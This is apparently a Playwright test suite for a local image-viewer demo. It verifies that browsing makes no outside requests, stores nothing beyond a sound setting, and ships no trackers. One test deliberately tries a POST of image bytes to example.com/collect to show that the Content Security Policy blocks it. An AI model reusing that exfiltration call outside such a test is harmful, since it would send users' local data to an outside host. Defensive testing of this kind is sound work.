import { test, expect } from '@playwright/test';
import { existsSync, readFileSync, readdirSync, statSync } from 'node:fs';
import { join } from 'node:path';
import { openApp, waitViewer, fixture, PROJECT, MANIFEST } from './helpers.mjs';

async function waitAllViewers(page) {
  await page.waitForFunction(() => {
    const viewers = [...document.querySelectorAll('.viewer')];
    return viewers.length === 5 && viewers.every((viewer) => viewer.dataset.state === 'image');
  });
}

async function persistedState(page) {
  return page.evaluate(async () => {
    const local = Object.fromEntries(Object.entries(localStorage));
    const session = Object.fromEntries(Object.entries(sessionStorage));
    let idb = [];
    try {
      if (indexedDB.databases) idb = (await indexedDB.databases()).map((db) => db.name).filter(Boolean);
    } catch { /* API not offered */ }
    let cacheKeys = [];
    try { if ('caches' in window) cacheKeys = await caches.keys(); } catch { /* unavailable on insecure origins */ }
    return { local, session, idb, cacheKeys };
  });
}

test('导入、自测与浏览只在本机进行：零额外请求、零持久化、CSP 阻断外联', async ({ page }) => {
  const requests = [];
  page.on('request', (request) => requests.push({ url: request.url(), method: request.method(), type: request.resourceType() }));
  await openApp(page, '#/gross');
  await waitAllViewers(page);
  await page.waitForTimeout(700);
  const origin = new URL(page.url()).origin;
  const baseline = requests.slice();
  expect(baseline.length).toBeGreaterThan(5);
  for (const request of baseline) {
    expect(request.method).toBe('GET');
    expect(new URL(request.url).origin).toBe(origin);
  }
  // The page never references external origins in requests.
  expect(baseline.some((r) => /google|analytics|sentry|cdn|unpkg|jsdelivr|fonts\./i.test(r.url))).toBe(false);

  // Local files: add to album, enter self-test, switch image, then use single viewer.
  const pngPath = fixture('暖橙_合成色卡.png');
  const jpgPath = fixture('青蓝_合成色卡.jpg');
  await page.locator('#page-gross [data-input-images]').setInputFiles([pngPath, jpgPath]);
  await waitViewer(page, '#page-gross [data-viewer]');
  await expect(page.locator('#page-gross [data-title]')).toHaveText('暖橙_合成色卡.png');
  await page.locator('#page-gross [data-reveal]').click();
  await page.locator('#page-gross [data-reveal]').click();
  await page.locator('#page-gross [data-action="next"]').click();
  await waitViewer(page, '#page-gross [data-viewer]');
  await page.locator('#page-gross [data-action="reset-filter"]').first().click();
  await page.locator('#page-gross [data-viewer-action="zoom-in"]').click();
  await page.locator('#page-gross [data-viewer-action="reset"]').click();

  await page.locator('.nav-tab[data-tab="single"]').click();
  await expect(page.locator('#app')).toHaveAttribute('data-page', 'single');
  await page.locator('#single-file').setInputFiles(fixture('紫粉_合成色卡.webp'));
  await waitViewer(page, '#single-viewer');
  await expect(page.locator('#single-title')).toHaveText('紫粉_合成色卡.webp');
  await page.locator('#single-viewer [data-viewer-action="zoom-in"]').click();
  await page.locator('#single-viewer [data-viewer-action="zoom-out"]').click();

  // Also verify TIFF decoding never reaches the network.
  await page.locator('#single-file').setInputFiles(fixture('多页_合成色卡.tif'));
  await waitViewer(page, '#single-viewer');
  await expect(page.locator('#page-single .viewer-meta')).toContainText('400 × 300');

  await page.waitForTimeout(600);
  const added = requests.slice(baseline.length);
  // Chromium reports in-memory blob: image loads as requests; they never hit the network.
  // A lazy same-origin icon fetch is also harmless. Nothing else may be requested.
  const networkAdded = added.filter((request) => !request.url.startsWith('blob:') && !request.url.startsWith('data:'));
  const unexpected = networkAdded.filter((request) => {
    try {
      const url = new URL(request.url);
      const lazyIcon = request.method === 'GET' && url.origin === origin && url.pathname.endsWith('/assets/app_icon.png');
      return !lazyIcon;
    } catch {
      return true;
    }
  });
  expect(unexpected).toEqual([]);
  expect(requests.every((request) => request.method === 'GET' && new URL(request.url).origin === origin)).toBe(true);

  // No image names, file bytes or blobs were written to any browser storage.
  const state = await persistedState(page);
  expect(state).toEqual({ local: {}, session: {}, idb: [], cacheKeys: [] });

  // CSP prevents exfiltration even if future code attempted an external fetch.
  const blocked = await page.evaluate(async () => {
    try {
      await fetch('https://example.com/collect', { method: 'POST', mode: 'no-cors', body: 'local-image-bytes' });
      return 'sent';
    } catch (error) {
      return `blocked:${error.name}`;
    }
  });
  expect(blocked).toMatch(/^blocked:/);
  await page.waitForTimeout(300);
  const afterBlocked = requests.slice(baseline.length).filter((request) => !request.url.startsWith('blob:'));
  expect(afterBlocked.every((request) => request.method === 'GET' && new URL(request.url).origin === origin)).toBe(true);
  expect(afterBlocked.length).toBeLessThanOrEqual(networkAdded.length + 1);
  expect(requests.some((request) => request.method !== 'GET')).toBe(false);
  expect(requests.some((request) => new URL(request.url).origin !== origin)).toBe(false);
});

test('刷新后本地图片清空、示例图库恢复；只记住音效开关', async ({ page }) => {
  await openApp(page, '#/gross');
  await waitAllViewers(page);
  await page.locator('#page-gross [data-input-images]').setInputFiles([fixture('暖橙_合成色卡.png'), fixture('青蓝_合成色卡.jpg')]);
  await waitViewer(page, '#page-gross [data-viewer]');
  await expect(page.locator('#page-gross [data-title]')).toHaveText('暖橙_合成色卡.png');
  await page.keyboard.press('Control+m');
  await expect(page.locator('#app')).toHaveAttribute('data-sound', 'off');
  const before = await persistedState(page);
  expect(before.local).toEqual({ 'pathonova-demo:sound': '0' });
  expect(before.session).toEqual({});
  expect(before.idb).toEqual([]);
  expect(before.cacheKeys).toEqual([]);
  // None of the local file names or blob URLs appear in storage.
  const serialized = JSON.stringify(before);
  expect(serialized).not.toContain('暖橙');
  expect(serialized).not.toContain('blob:');

  // Reload: same URL/hash, only the demo library returns; sound preference remains.
  await page.reload();
  await page.waitForSelector('#app[data-ready="true"]');
  await expect(page.locator('#app')).toHaveAttribute('data-sound', 'off');
  await expect(page.locator('#page-gross .file-row')).toHaveCount(MANIFEST.filter((entry) => entry.kind === 'gross').length);
  expect(await page.locator('#page-gross .file-name').allTextContents()).not.toContain('暖橙_合成色卡.png');
  await expect(page.locator('#single-title')).toHaveText(MANIFEST.find((entry) => entry.kind === 'micro').displayName || MANIFEST.find((entry) => entry.kind === 'micro').file);
  const after = await persistedState(page);
  expect(after.local).toEqual({ 'pathonova-demo:sound': '0' });
  expect(after.session).toEqual({});
  expect(after.idb).toEqual([]);
  expect(after.cacheKeys).toEqual([]);
});

test('站点静态文件不含外联资源、统计脚本或私有数据路径', async () => {
  const html = readFileSync(join(PROJECT, 'public', 'index.html'), 'utf8');
  const csp = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)"/)?.[1] || '';
  expect(csp).toContain("default-src 'self'");
  expect(csp).toContain("connect-src 'self'");
  expect(csp).toContain("object-src 'none'");
  expect(csp).toContain("form-action 'none'");
  // No remote scripts/styles/fonts/images in the app shell.
  expect(html).not.toMatch(/<(script|link|img|iframe|source)[^>]+(src|href)=["']https?:/i);
  expect(html).not.toMatch(/@import\s+url\(\s*["']?https?:/i);
  const publicDir = join(PROJECT, 'public');
  const files = [];
  const walk = (dir) => {
    for (const name of readdirSync(dir)) {
      const full = join(dir, name);
      if (statSync(full).isDirectory()) walk(full);
      else files.push(full);
    }
  };
  walk(publicDir);
  expect(files.some((f) => f.includes(`${join('public', 'demo')}`) && /\.(onnx|npz|npy|pt|pth|svs)$/i.test(f))).toBe(false);
  expect(files.some((f) => f.endsWith('package.json') || f.endsWith('playwright.config.mjs'))).toBe(false);
  for (const file of files.filter((f) => /\.(html|css|js|json|webmanifest)$/i.test(f))) {
    const text = readFileSync(file, 'utf8');
    expect(text, file).not.toMatch(/models\/study|atlas_pixels|data\/private|study_engine|onnxruntime/i);
    // No analytics, no trackers, no persistent storage beyond the sound preference.
    expect(text, file).not.toMatch(/google-analytics|googletagmanager|gtag\(|mixpanel|sentry\.io|amplitude|posthog|hotjar/i);
    expect(text, file).not.toMatch(/indexedDB|serviceWorker|navigator\.sendBeacon/i);
  }
  // The manifest only lists files inside the shipped public directory.
  expect(MANIFEST.length).toBeGreaterThanOrEqual(8);
  for (const entry of MANIFEST) {
    expect(entry.kind === 'gross' || entry.kind === 'micro').toBe(true);
    expect(existsSync(join(publicDir, 'demo', entry.file))).toBe(true);
    expect(entry.sourcePage).toMatch(/^https?:\/\//);
    expect(entry.license).toBeTruthy();
    expect(entry.author).toBeTruthy();
  }
  expect(readFileSync(join(publicDir, 'assets', 'js', 'sound.js'), 'utf8')).toContain('pathonova-demo:sound');
  const scripts = files.filter((f) => f.endsWith('.js'));
  for (const script of scripts) {
    const text = readFileSync(script, 'utf8');
    const storageWrites = text.match(/localStorage\.(setItem|removeItem|clear)/g) || [];
    if (storageWrites.length) {
      expect(script.endsWith('sound.js'), `${script} unexpectedly writes to storage`).toBe(true);
    }
  }
});
